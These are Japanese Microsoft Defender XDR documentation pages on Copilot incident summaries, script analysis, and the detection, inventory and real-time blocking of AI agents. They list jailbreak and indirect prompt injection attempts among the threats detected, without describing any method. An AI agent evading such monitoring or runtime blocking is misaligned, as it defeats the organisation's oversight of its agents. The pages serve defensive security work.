    結果の証拠をクリックすると、Copilot の結果ウィンドウからファイル、IP、または URL ページに移動できます。
3. [ **プロンプトの表示] を** 選択して、推奨されるプロンプトを表示します。 推奨されるプロンプトは、特定のインシデントの最も重要な情報に基づいて、関連するフォローアップの質問を表示します。

    推奨されるプロンプトを選択して、デバイスの概要、ID の概要、関連する脅威インテリジェンスなど、インシデントに関連する特定の資産に関する詳細情報を取得します。

    [Image: インシデントの概要カードに関する Copilot 推奨プロンプトを示すスクリーンショット。]
4. インシデントの概要カードの上部にある [**その他のアクション**] 省略記号 (...) を選択して、概要をコピーまたは再生成するか、Security Copilot ポータルで概要を表示します。 [**Security Copilot で開く**] を選択すると、Security Copilot スタンドアロン ポータルの新しいタブが開き、プロンプトを入力したり、他のプラグインにアクセスしたりできます。

    [Image: インシデントの概要カードで使用できるアクションを示すスクリーンショット。]

#### Copilot インシデントの概要設定を管理する (プレビュー)

既定では、Copilot はユーザーが開くインシデントごとに概要を生成しますが、この設定を変更してインシデントの概要を特定のインスタンスでのみ表示できます。 サマリーを生成することを選択できます。

- 常に (開かれたすべてのインシデントに対して)
- インシデントの重大度レベルに基づく
- オンデマンドのみ

Microsoft Sentinelで Copilot インシデントの概要の設定を変更するには、次の手順に従います。

1. Microsoft Sentinel のナビゲーション ペインで、セットアップと構成設定Defender の Copilot に移動します。

    [Image: Microsoft Sentinelの Copilot 設定ページを示すスクリーンショット。]
2. [ **基本設定] で**、[ **インシデントの概要の生成**] を選択します。
3. 好みに応じて、[ **自動生成]** または **[オンデマンドの生成]** を選択します。
4. **[自動生成**] を選択した場合は、[**常に**] または [**インシデントの重大度**] を選択します。 [ **インシデントの重大度**] を選択した場合は、Copilot がインシデントの概要を自動的に生成する *最小* 重大度レベルを選択します。

    [Image: Microsoft Sentinelの [Copilot の設定] 設定ページを示すスクリーンショット。]
5. [**保存**] を選択します。

- [ **インシデントの重大度**] を選択すると、1 日にレビューされた各重大度レベルのインシデント数の見積もりが、推定 SCU 消費量と共に表示されます。

    [Image: 各重大度レベルのインシデントのおおよその数を示すスクリーンショット。]
- Copilot は、生成されたインシデントの概要を 1 週間保存します。 選択したインシデントに既に概要がキャッシュに含まれており、インシデントが大幅に変更されなかった場合、設定に関係なく、サマリーは自動的に無償で再表示されます。
- 自動的に生成されないインシデントのオンデマンドの概要を生成するには、[ **生成** ] ボタンを選択します。

    [Image: インシデント ページの [概要の生成] ボタンを示すスクリーンショット。]

### インシデントの概要プロンプトのサンプル

Security Copilot スタンドアロン ポータルでは、次のプロンプトを使用してインシデントの概要を生成できます。

- *Defender インシデント {インシデント ID} の概要を指定します。*

ヒント

Security Copilot ポータルでインシデントの概要を生成する場合は、プロンプトに ***Defender*** という単語を含め、インシデントの概要機能によって結果が確実に提供されるようにします。

### インシデントの概要に関するフィードバックを提供する

Microsoftでは、インシデントの概要機能を継続的に改善するために重要であるため、Copilotにフィードバックを提供することを強くお勧めします。 概要に関するフィードバックを提供するには、Copilot ウィンドウの下部にある[Image: DefenderカードのCopilotにあるフィードバック ボタンのスクリーンショット]を選択します。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-copilot-m365d-script-analysis"} -->
## Microsoft Defender の Microsoft Copilot によるスクリプト分析 - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-m365d-script-analysis
- Summary: Microsoft Defender の Microsoft Copilot スクリプト分析を使用して、スクリプトとコマンド ラインを調査します。

セキュリティ チームは、Microsoft Defender ポータルの[Microsoft Security Copilot](https://learn.microsoft.com/ja-jp/security-copilot/microsoft-security-copilot)から AI を利用した調査機能を使用して、悪意のあるスクリプトや疑わしいスクリプトやコマンド ラインの分析を高速化できます。

このガイドでは、スクリプト分析機能とそのしくみについて説明します。生成された結果に関するフィードバックを提供する方法も含まれます。

### 始める前の準備

Security Copilotを初めて使用する場合は、次の記事を読んで理解する必要があります。

- [Security Copilot とは](https://learn.microsoft.com/ja-jp/security-copilot/microsoft-security-copilot)
- [Security Copilot の使用体験](https://learn.microsoft.com/ja-jp/security-copilot/experiences-security-copilot)
- [Security Copilot の使用を開始する](https://learn.microsoft.com/ja-jp/security-copilot/get-started-security-copilot)
- [Security Copilotでの認証について](https://learn.microsoft.com/ja-jp/security-copilot/authentication)
- [Security Copilotでのプロンプト](https://learn.microsoft.com/ja-jp/security-copilot/prompting-security-copilot)

[Microsoftランサムウェア ガイダンス](https://learn.microsoft.com/ja-jp/security/ransomware)のような最も複雑で高度な攻撃は、スクリプトや PowerShell コマンド ラインの使用など、さまざまな方法で検出を回避します。 さらに、これらのスクリプトは難読化されることが多いため、検出と分析の複雑さが増します。 セキュリティ運用チームは、スクリプトをすばやく分析して機能を理解し、適切な軽減策を適用し、攻撃がネットワーク内でさらに進行するのを直ちに停止する必要があります。

スクリプト分析機能により、セキュリティ チームは外部ツールを使用せずにスクリプトを検査できるようになります。 スクリプト分析機能により、分析の複雑さが軽減され、課題が最小限に抑えられ、セキュリティ チームはスクリプトを悪意のある、または無害なものとして迅速に評価して識別できます。

### Microsoft DefenderでのSecurity Copilot統合

スクリプト分析機能は、Security Copilotへのアクセスをプロビジョニングした顧客向けのMicrosoft Defender ポータルで使用できます。

スクリプト分析は、Microsoft Defender XDR プラグインを通じてSecurity Copilotスタンドアロン エクスペリエンスでも使用できます。 Microsoft Defender XDRプラグインの詳細については、[Security Copilotにプレインストールされているプラグインを](https://learn.microsoft.com/ja-jp/security-copilot/manage-plugins#preinstalled-plugins)参照してください。

### 主要なスクリプト分析機能

スクリプト解析機能は、インシデントページのインシデントグラフ下の攻撃ストーリー内およびデバイスタイムラインビューでアクセスできます。 詳細は [「デバイスのタイムラインを調査](https://learn.microsoft.com/ja-jp/defender-endpoint/investigate-machines#investigate-device-timeline)する」をご覧ください。

分析を開始するには、次の手順を実行します。

1. インシデント ページを開き、左側のウィンドウで項目を選択して、インシデント グラフの下に攻撃ストーリーを開きます。 攻撃ストーリー内で、分析するスクリプトまたはコマンド ラインを含むイベントを選択します。 分析を開始するには、**[分析]** をクリックします。

    [Image: 攻撃ストーリー ビューのスクリプト分析ボタンを示すスクリーンショット。]

    あるいは、デバイスのタイムライン ビューで検査するイベントを選択することもできます。 ファイルの詳細ウィンドウで、**[分析]** を選択してスクリプト分析機能を実行します。

    [Image: デバイス タイムラインの [分析] ボタンを示すスクリーンショット。]
2. Copilot はスクリプト分析を実行し、その結果を Copilot ウィンドウに表示します。 スクリプトを展開するには **[コードの表示]** を選択し、展開を閉じるには **[コードの非表示]** を選択します。

    [Image: スクリプト分析結果内の [コードの表示と非表示] オプションを強調表示しているスクリーンショット。]
3. [ **MITRE 手法の表示** ] を選択して、スクリプトに関連付けられている MITRE ATT&CK 手法を表示します。 この情報は、スクリプトで使用される手法と、それが環境に与える影響を理解するのに役立ちます。 [ **MITRE 手法を非表示にする]** を選択して展開を閉じます。

    [Image: スクリプト分析結果内の [MITRE 手法の表示と非表示] オプションを強調表示しているスクリーンショット。]
4. スクリプト分析カードの右上にある **その他のアクション** の省略記号 (...) を選択すると、結果をコピーまたは再生成したり、Security Copilot のスタンドアロン エクスペリエンスで結果を表示したりできます。 **[Security Copilotで開く**] を選択すると、Copilot スタンドアロン ポータルに新しいタブが開き、プロンプトを入力して他のプラグインにアクセスできます。

    [Image: Copilot スクリプト分析カードの [その他のアクション] オプションを示すスクリーンショット。]
5. 結果を確認し、情報を使用して、インシデントに対する調査と対応をガイドします。

### サンプル スクリプト分析プロンプト

Security Copilotスタンドアロン ポータルでは、次のプロンプトを使用してスクリプトを識別および分析できます。

- *Defender インシデント {インシデント ID} のスクリプトを特定します。 これらの悪意のあるスクリプトですか?*

ヒント

Security Copilot ポータルでスクリプトを分析する場合、スクリプト分析機能によって結果が確実に提供されるように、プロンプトに ***Defender*** という単語を含めることをお勧めします。

### スクリプト分析に関するフィードバックを提供する

Microsoft では、機能の継続的な改善に不可欠であるため、Copilot にフィードバックを提供することを強くお勧めします。 フィードバックアイコンを選択することで、[Image: DefenderカードのCopilot回答に対するフィードバック入力のスクリーンショットを選択できます。]スクリプト分析カードの最後に掲載されています。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-for-ai/ai-agent-detection-protection"} -->
## Microsoft Defenderを使用して AI エージェントに対する脅威を検出して調査する (プレビュー) - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-detection-protection
- Summary: Microsoft Defender を使用して、AI エージェントへの脅威を検出、調査、ハンティングする方法を学びます。

Important

現在、この機能はパブリック プレビュー段階にあります。 Microsoft Defender プレビューの用語は、パブリック プレビュー段階の機能に適用されます。

デプロイされた AI エージェントは自律的に動作し、ツールを呼び出し、データにアクセスし、自然言語入力に応答して接続されたシステムに対してアクションを実行します。 これにより、継続的な検出と調査が重要になります。 Microsoft Defenderは、疑わしいエージェントと悪意のあるエージェントの動作を検出し、ほぼリアルタイムでアラートを提供し、セキュリティ チームがインシデントを調査し、根本原因と爆発半径全体を追跡できるようにします。

Microsoft Defenderは、サポートされているエージェント プラットフォームで使用できる拡張検出機能を含め、[Microsoft Agent 365](https://learn.microsoft.com/ja-jp/microsoft-agent-365/overview) で管理される AI エージェントに対する脅威をセキュリティ チームが検出して調査できるようにします。 実行時に安全でないエージェントアクションをブロックするには、「[Microsoft Defenderを使用してリアルタイムで AI エージェントを保護](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-real-time-protection)する」を参照してください。

### 前提条件

- Microsoft 365 アプリ コネクタを含む AI エージェントのセキュリティを有効にして、AI エージェント アクションの Agent 365 監視データを収集します。 [Microsoft Defenderを使用して AI エージェントのセキュリティを有効にする](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/get-started-defender-security-for-ai)を参照してください。
- AIエージェントがMicrosoft 365に対して可観測性データを必ず送信するようにしましょう:

    - Microsoft Copilot Studio、Microsoft Foundry、およびMicrosoft Copilot Agent Builderで構築された宣言型エージェントは、デフォルトでMicrosoft 365に可観測性データを送信します。
    - 他のプラットフォーム上に構築された AI エージェントの場合は、Agent 365[開発ライフサイクルのドキュメント](https://learn.microsoft.com/ja-jp/microsoft-agent-365/developer/a365-dev-lifecycle#1-build-and-run-agent)で説明されているように、Microsoft Agent 365 SDK を使用して監視を有効にします。
        注:

        脅威検出は公開されているMicrosoft Foundryエージェントのみでサポートされています。 未公開エージェント、特に遊び場環境でのみ使われるエージェントはサポートされていません。 詳細については、[Foundryポータルの「Microsoft CopilotおよびMicrosoft Teamsへのエージェント公開](https://learn.microsoft.com/ja-jp/azure/foundry/agents/how-to/publish-copilot?tabs=portal)」をご覧ください
- エンドポイントで実行されるローカル AI エージェントに対する脅威を検出するには、[Microsoft Defender for Endpointで AI エージェントランタイム保護](https://learn.microsoft.com/ja-jp/defender-endpoint/configure-ai-agent-runtime-protection)を設定します。 Microsoft Defender for Endpointはアクティブ モードで実行する必要があります。 ローカル エージェントは、クラウド エージェントとは別にオンボードされます。
- *(オプション)* AIエージェントアラートの [プロンプト証拠収集](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-real-time-protection#control-prompt-evidence-in-alerts) を設定します。 ローカル Windows エージェントの場合、[デバイス レベルの設定](https://learn.microsoft.com/ja-jp/defender-endpoint/configure-ai-agent-runtime-protection#configure-prompt-evidence-collection)により、AI エージェントのランタイム保護が構成されているときにデータ収集を有効または無効にすることができます。 機能のデフォルト設定とプライバシーに関するガイダンスについては、[概要](https://learn.microsoft.com/ja-jp/defender-endpoint/ai-agent-runtime-protection-overview#prompt-evidence-collection)をご覧ください。

### ほぼリアルタイムで AI エージェントの脅威を検出する

Microsoft DefenderはAIエージェントの活動を継続的に監視し、すべてのAgent 365管理エージェントに対して不審かつ悪意のある行動を検出します。 Defenderはエージェントのテレメトリ、ツールの使用、実行パターンを分析し、*脱獄試み*、*間接プロンプト注入(XPIA)試み*、*悪意あるコンテンツの伝播*、*秘密情報や認証情報の漏洩*、*回避技術*、*大規模言語モデル(LLM)偵察*、*疑わしいユーザーやIPアクセス*などの脅威を特定します。

Microsoft Defenderは、検出を Defender ポータルでほぼリアルタイムのアラートとして表示し、セキュリティ チームは、アラートトリアージ、インシデントの相関関係、高度なハンティングなど、使い慣れたセキュリティ操作ワークフローを使用して調査できるようにします。

詳細については、[Microsoft Defender ポータルの「インシデントとアラート](https://learn.microsoft.com/ja-jp/defender-xdr/incidents-overview)」を参照してください。

ほぼリアルタイムの検出は、Agent 365監視データに依存しており、インシデントと脅威ハンティングを調査するための貴重なコンテキストも提供します。 Microsoft Defenderこのデータを分析して、疑わしいエージェントの動作を特定し、アラートを生成します。

検出をトリガーしたプロンプト スニペットを使用してアラート調査を強化するには、プロンプト証拠の収集を有効にします。 詳細については、「 [警告のプロンプト証拠を制御する](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-real-time-protection#control-prompt-evidence-in-alerts)」を参照してください。

### 高度なハンティングを使用して AI エージェントの脅威を調査し、リスクを探す

Microsoft Defenderは、AI エージェントのアラートをインシデントに関連付け、関連するコンテキストを表示して、セキュリティ チームが影響をすばやく評価し、対応の優先順位を付けることができます。 高度なハンティングを使用すると、アナリストは Kusto クエリ言語 (KQL) を使用して Agent 365 の監視データにクエリを実行し、インシデントを調査し、環境内のリスクを探すことができます。

#### インシデントとアラートを調査する

Microsoft Defenderは、ほぼリアルタイムの検出からの AI エージェント アラートをインシデントに関連付けます。 リアルタイムの保護ブロックイベントは `BehaviorInfo` テーブルに挙動として記録され、調査中のアラートと関連付けることができます。

セキュリティ アナリストは、インシデント グラフと調査エクスペリエンスを使用して、関与するエンティティ間の関係や AI エージェントの脅威の爆発半径など、潜在的な攻撃の完全なコンテキストを理解できます。 詳細については、[Microsoft Defender ポータルの「インシデントとアラート](https://learn.microsoft.com/ja-jp/defender-xdr/incidents-overview)」を参照してください。

注:

Microsoft Prompt Shields for Foundry、Copilot Studio、Microsoft Copilot Agent Builderのブロックイベントも挙動として記録されます。

#### 高度なハンティングを使用してアラートとAgent 365監視データを関連付け、リスクを検出する

Microsoft Defenderの高度なハンティングを使用すると、セキュリティ チームは、Kusto 照会言語 (KQL) を使用して、他のセキュリティ データと共にAgent 365監視データを照会できます。 これにより、エージェント、アプリケーション、ID、デバイスのプロアクティブな脅威ハンティング、インシデント調査、根本原因分析がサポートされます。

たとえば、Advanced Hunting を使用して次のことができます。

- 特定のエージェント ツールの呼び出しをトレースし、関連するアラートまたはブロック イベントと関連付ける
- 検出された AI エージェントの脅威の根本原因と範囲を調査する
- 環境全体で異常な実行パターンまたは危険なエージェントの動作を特定する
- エージェント アクティビティシグナルに基づいてカスタム検出ルールを構築する

#### AI エージェント調査用の高度なハンティング テーブル

次の高度なハンティング テーブルでは、 [AI エージェントの構成](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-inventory#discover-and-assess-ai-agents-using-advanced-hunting)、アラート、アクティビティを可視化できます。 これらのテーブルを個別にクエリするか、関連付けてインシデントを調査し、エージェント関連のリスクを探すことができます。

| テーブル名 | 説明 | 一般的なユース ケース |
| --- | --- | --- |
| [AlertInfo](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-alertinfo-table) | ほぼリアルタイムの検出に関連するアラートを含む、Microsoft Defenderによって生成されたアラート メタデータが含まれます。 | AI エージェントのアラートを調査し、アラート コンテキストを理解し、関連するインシデントとエンティティにピボットします。 |
| [CloudAppEvents](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-cloudappevents-table) | エージェント アクション、ツールの呼び出し、データ アクセス イベントなど、AI エージェント アクティビティのAgent 365監視データが含まれます。 | 疑わしいエージェントの動作を検出し、エージェントのアクションをトレースし、Agent 365監視データを使用して根本原因分析を実行します。 |
| [AgentsInfo](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-agentsinfo-table) | エージェント ID、プラットフォーム、所有権、メタデータなど、AI エージェントのインベントリと構成の詳細が含まれます。 | エージェントの姿勢を確認し、危険なエージェントまたは正しく構成されていないエージェントを特定し、エージェント ID をアラートとアクティビティと関連付けます。 |
| [AlertEvidence](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-alertevidence-table) | エージェント、ユーザー、ツール、URL、リソースなど、アラートに関連付けられているエンティティと成果物が含まれます。 | アラートのスコープを理解し、AI エージェント インシデントに関連する関連エンティティを特定します。 |
| [BehaviorInfo](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-behaviorinfo-table) | リアルタイムの保護ブロックイベントをクエリ可能なテレメトリとして記録する動作を含みます。 | リアルタイム保護イベントに基づいて、カスタム検出、ハンティング クエリ、ダウンストリーム自動化を構築します。 |
| [BehaviorEntities](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-behaviorentities-table) | エージェント、ユーザー、ツール、リソースなどの動作に関連付けられているエンティティと成果物が含まれます。 | 動作を関連エンティティと関連付けて、リアルタイム保護イベントのスコープを調査します。 |
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-for-ai/ai-agent-inventory"} -->
## ai エージェントを検出し、Microsoft Defenderを使用してセキュリティ体制を評価する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-inventory
- Summary: AI エージェントを検出し、そのリスクとセキュリティ体制を確認し、Microsoft Defenderの推奨事項、インシデント、アラート、高度なハンティングにアクセスする方法について説明します。

Microsoft Defenderは、組織内の AI エージェントの一元的なインベントリを提供し、そのセキュリティ体制を評価します。

インベントリには次のものが含まれます。

- Microsoft Copilot Studio、Microsoft Foundry、Microsoft 365、[サポートされている非Microsoft プラットフォーム](https://learn.microsoft.com/ja-jp/microsoft-agent-365/admin/agent-registry)で構築されたエージェント。
- エンドポイントデバイス上で発見された[ローカルAIエージェント](https://learn.microsoft.com/ja-jp/defender-endpoint/local-agent-discovery-overview)。

Microsoft Defender ポータルの **[AI エージェント]** ページを使用して、エージェントの構成、リスク レベル、リスク インジケーター、推奨事項、アラート、ツール、ID、および関連するセキュリティ コンテキストを確認します。 高度なハンティングを使用して、エージェントのインベントリと構成データのクエリを実行することもできます。

### 前提条件

- クラウドエージェントについては、Microsoft 365コネクタを含むAIエージェントのセキュリティを有効にしてください。 [Microsoft Defenderを使用して AI エージェントのセキュリティを有効にする](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/get-started-defender-security-for-ai)を参照してください。
- エンドポイント上で動作するローカルAIエージェントを見つけるには、 [ローカルAIエージェント発見の前提条件](https://learn.microsoft.com/ja-jp/defender-endpoint/discover-local-ai-agents#prerequisites)を満たす必要があります。 ローカルエージェントは別途オンボーディングされ、ディスカバリーにはAIエージェントのランタイム保護を有効にする必要はありません。

### AI エージェントのリスクとセキュリティ体制を確認する

エージェントの全体的なリスク、曝露範囲、影響範囲、リスク指標、利用可能なセキュリティ推奨事項をレビューします。

使用可能なリスク インジケーター、推奨事項、タブ、およびサポート証拠は、エージェントの種類と、そのエージェントで使用できるセキュリティ情報によって異なります。

AI エージェントのリスクとセキュリティ体制を確認するには:

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. 左側のナビゲーション ウィンドウで、 **資産**&gt;**AI エージェント**を選択します。
3. **「クラウドエージェント」**タブを選択します。

    インベントリには、次のリスク関連の列が含まれています。

    - **動的エージェントリスク**:エージェントに表示される全体的なリスクレベル。
    - **曝露レベル** および **爆風半径レベル**:侵害の可能性や潜在的な影響に関する利用可能な評価。
    - **露出指標**:エージェントの侵害の可能性に関連するセキュリティ条件。
    - **影響範囲インジケーター**: エージェントが侵害された場合の潜在的な影響に関連するセキュリティ条件。
    - **推奨**事項:エージェントに対する有効なセキュリティ推奨事項の数と重大度。
    - **アラート**:エージェントに関連付けられたアクティブなアラートの数と重大度。

    [Image: 全体的なリスク、露出度、影響範囲、およびセキュリティ指標を示すクラウドエージェント インベントリのスクリーンショット。]

    このスクリーンショットのエージェント名、識別子、および要約数は一例です。
4. 高リスクエージェントを先に確認するには、 **動的エージェントリスク** 列を降順に並べ替えてください。
5. フィルターバーを使用して、 **ダイナミックエージェントリスク**、 **実行レベル**、 **露出レベル**、または **爆風半径レベル**でインベントリを絞り込みます。 **エージェント名**、**プラットフォーム**、**ステータス**で絞り込むこともできます。
6. エージェントのリスク値を選択して、その実行時間、曝露、および影響範囲のレベルを確認します。

    **N/A**をリスクがないものと解釈したり、曝露量と影響範囲から代替の総合値を算出したりしないでください。 「 [動的エージェントリスクが利用できない場合](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-risk-assessment#when-dynamic-agent-risk-isnt-available)」をご覧ください。
7. [ **列のカスタマイズ** ] を選択して、インベントリ内の列を追加、削除、または並べ替えます。
8. エージェントを選択して詳細ウィンドウを開きます。

    ペインには、選択したエージェントで使用できるリスクと構成の情報が表示されます。
9. [ **エージェントを開く] ページ** を選択して、エージェントの詳細を確認します。

    [ **概要** ] タブには、エージェントで使用できるセキュリティと構成の情報が表示されます。これには次のものが含まれます。

    - 総合的なリスク、稼働時間、暴露、影響範囲のレベル、および関連する指標。
    - エージェント構成の詳細。
    - 本人確認および認証情報。
    - エンドポイントおよびユーザーのコンテキスト(利用可能な場合)。
    - 攻撃対象領域の関係性。
    - アクティブなアラート。
    - セキュリティ上の推奨事項。
    - ツール。
    - モデルコンテキストプロトコル(MCP)サーバー。
10. エージェントで使用できる追加のタブを確認します。

    - セキュリティ **に関する推奨事項を** 選択して、エージェントに関連付けられている体制に関する推奨事項を確認します。 推奨事項を選択して、[ **概要** ] タブで説明とサポート証拠を確認し、[ **修復手順** ] タブで修正アクションを実行し、[ **公開された資産** ] タブで影響を受けるエージェントを確認します。
    - [ **インシデントとアラート** ] を選択して、エージェントに関連付けられているセキュリティ インシデントとアラートを確認します。 インシデントを選択して詳細ウィンドウを開くか、[ **インシデント ページを開く** ] を選択して完全な調査エクスペリエンスを実現します。

    使用可能なタブは、エージェント プラットフォームと、エージェントに関連付けられているセキュリティ情報によって異なります。

エージェント全体のリスク、露出、および影響範囲の詳細については、「[Microsoft Defender における AI エージェントリスクの理解](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-risk-assessment)」を参照してください。 指標の例や関連する推奨事項については、「[AIエージェントのリスク指標および推奨事項](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-risk-indicators-recommendations)」を参照してください。

エージェントの脅威の調査の詳細については、「Microsoft Defenderを[使用して AI エージェントに対する脅威を検出して調査する](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-detection-protection)」を参照してください。

Microsoft Entra ID 保護 における調査および対応手順については、「[エージェントリスクの調査](https://learn.microsoft.com/ja-jp/entra/id-protection/concept-risky-agents#investigate-risk)」を参照してください。

### 高度なハンティングを使用して AI エージェントを検出して評価する

Advanced Hunting の [AgentsInfo テーブル](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-agentsinfo-table) には、AI エージェントとそのセキュリティ関連プロパティのインベントリが表示されます。

テーブルを使用して次の手順を実行します。

- 環境内の AI エージェントを検出します。
- 認証、アクセス制御、ツール、ナレッジ ソース、オーケストレーション設定、エンドポイント コンテキスト、ユーザー コンテキストなど、使用可能なエージェントのプロパティを確認します。
- エージェント インベントリ情報を他のセキュリティ データと関連付ける。

注:

`AgentsInfo` テーブルは、Microsoft Agent 365遷移の一部として、前の`AIAgentsInfo` テーブルを置き換えます。 詳細については、「[Microsoft Copilot Studioと Foundry エージェントのセキュリティ機能を Microsoft Microsoft Agent 365 に移行する」を](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/transition-agent-security-to-agent-365)参照してください。

エージェント インベントリ データのクエリを実行するには:

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. **調査と対応**&gt;**ハンティング**&gt;**高度なハンティング** を選択します。
3. `AgentsInfo` テーブルに対してクエリを実行します。

    Microsoftによって管理される事前構築済みクエリを使用するには、[**クエリ**] タブを選択し、[**AI エージェント]** を選択します。 詳細については、「 [サンプル クエリ](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-agentsinfo-table)」を参照してください。

    各エージェントの最新のレコードを返すには、次のクエリを実行します。

    ```kusto
    AgentsInfo
    | summarize arg_max(Timestamp, *) by AgentId
    | where LifecycleStatus != "Deleted"
    ```

[Image: Microsoft Defender の Advanced Hunting のスクリーンショットで、AgentsInfo クエリとエージェントインベントリ結果が表示されます。]

重要

`AgentsInfo` テーブルには、時間の経過に伴う各エージェントの複数のスナップショットが格納されます。 `arg_max(Timestamp, *)`を使用して、各エージェントの最新の状態を返します。 詳細については、 [arg_max() 集計関数](https://learn.microsoft.com/ja-jp/kusto/query/arg-max-aggregation-function)を参照してください。

詳細情報:

- エンドポイント デバイスで検出されたローカル エージェントに対してクエリを実行するには、「[Microsoft Defender for Endpointでローカル AI エージェントを検出](https://learn.microsoft.com/ja-jp/defender-endpoint/discover-local-ai-agents)する」を参照してください。
- 高度なハンティングの詳細については、「advanced Hunting [in Microsoft Defenderで脅威を事前に検出](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-overview)する」を参照してください。

### GCC顧客向けの機能提供状況

AI 機能向けの Microsoft Defender セキュリティは、GCC と商用製品で異なります。 以下の表は、GCCにおけるAIエージェント発見およびセキュリティ体制の利用可能性を示しています。

| 能力 | GCC |
| --- | --- |
| **エージェントの発見とインベントリ** | Supported |
| **エージェントのリスク評価** | サポートしていません |
| **セキュリティに関する推奨事項** | サポートしていません |
| **攻撃面グラフ** | サポートしていません |

一般的な政府環境要件については、[米国政府向けのMicrosoft Defender XDR](https://learn.microsoft.com/ja-jp/defender-xdr/usgov)を参照してください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-for-ai/ai-agent-real-time-protection"} -->
## Microsoft Defenderを使用して AI エージェントをリアルタイムで保護する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-real-time-protection
- Summary: 安全でない AI エージェントアクションをリアルタイムでブロックし、Microsoft Defenderでリアルタイム保護規則を構成する方法について説明します。

デプロイされた AI エージェントは自律的に動作し、ツールを呼び出し、データにアクセスし、自然言語入力に応答してアクションを実行します。 Microsoft Defenderは、実行時に AI エージェントが安全でないアクションを実行するのを防ぐためのリアルタイム保護を提供し、ポリシーとルールを使用してその保護を制御できます。

AI エージェントの脅威が発生した後にそれらを検出、調査、探索するには、「[Microsoft Defender を使用して AI エージェントに対する脅威を検出して調査する](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-detection-protection)」を参照してください。

Note

リアルタイム保護ポリシーは現在、Microsoft Foundryエージェント、Microsoft Copilot Studioエージェント、およびAgent 365ツールサーバー(WorkIQおよびカスタムMCP)のみをサポートしています。 追加のエージェントタイプへのサポートはまだ利用できません。

Important

\*\*Copilot Studio エージェントのブロック有効化を維持するには、2026 年 12 月 23 日までに対応が必要です。Copilot Studio 向けの既存の Microsoft Defender リアルタイム保護オンボーディング体験は、2026 年 12 月 23 日に終了します。 自動テナントレベルのオンボーディングは、Security for AI エージェントが有効なテナント内のサポートされている Copilot Studio エージェント向けに、2026 年 11 月 22 日から公開プレビューとして開始されました。 既存のブロック設定は自動的に移行されません。 ブロックを維持するには、2026年12月23日までに以下の手順を完了してください:

1. 「設定&gt; セキュリティ for AI &gt; 開始する&gt; Copilot Studio」で既存のオンボーディングを無効にします。
2. Power Platform 管理センターで Microsoft Defender を脅威検出プロバイダーとして構成した場合:

- セキュリティ&gt;脅威検出&gt;Copilot Studioエージェント向けの追加の脅威検出および保護へ進みます。
- 構成済みの環境または環境グループを選択します。
- Defenderに登録されたエンドポイント リンク (\*\*https://mcsaiagents.security.core.microsoft/v1/protection) と Azure Entra アプリ ID をクリアします。
- 「保存」を選択し、構成された各環境または環境グループごとにこれを繰り返します。

1. このページで説明されているように、リアルタイム保護ルールを構成し、ブロックルールを再作成して有効にします。 廃止後は、リアルタイム保護は新しいリアルタイム保護ルールのみによって管理されます。 有効なブロックルールの対象外のエージェントは監査モードで動作し、ブロック操作を行わずにセキュリティアラートを生成します。

### 前提条件

- Microsoft 365 アプリ コネクタを含む AI エージェントのセキュリティを有効にします。 [Microsoft Defenderを使用して AI エージェントのセキュリティを有効にする](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/get-started-defender-security-for-ai)を参照してください。
- ローカル エージェントは、クラウド エージェントとは別にオンボードされます。 エンドポイントで実行されるローカル AI エージェントを保護するには、[Microsoft Defender for Endpointで AI エージェントのランタイム保護を](https://learn.microsoft.com/ja-jp/defender-endpoint/configure-ai-agent-runtime-protection)設定します。 Microsoft Defender for Endpointはアクティブ モードで実行する必要があります。

### リアルタイム保護のしくみ

リアルタイム保護は、エージェント ループ全体の AI エージェント アクティビティを検査し、実行前に危険なアクションをブロックします。 カバレッジは、エージェントの種類によって異なります。

- **Agent 365 Tooling Servers(GA):**Defender は [Work IQ MCP](https://learn.microsoft.com/ja-jp/microsoft-agent-365/tooling-servers-overview) と統合し、ツール呼び出しや応答を評価し、[Agent 365 にオンボーディングされた](https://learn.microsoft.com/ja-jp/microsoft-365/admin/manage/manage-tools-for-agent)顧客 MCP ツールの呼び出しも含みます。
- **ファウンドリーエージェント(プレビュー):** 保護はユーザーのリクエスト、エージェント応答、ツール呼び出しおよび応答を評価します。
- **Copilot Studio エージェント(プレビュー):**現在、Protection はツール呼び出しのみを評価しています。

Note

Copilot Studio エージェントのリアルタイム保護は、標準エージェントハーネスを使用して構築されたエージェントのみでサポートされています。

リアルタイム保護ルールには2種類あります:

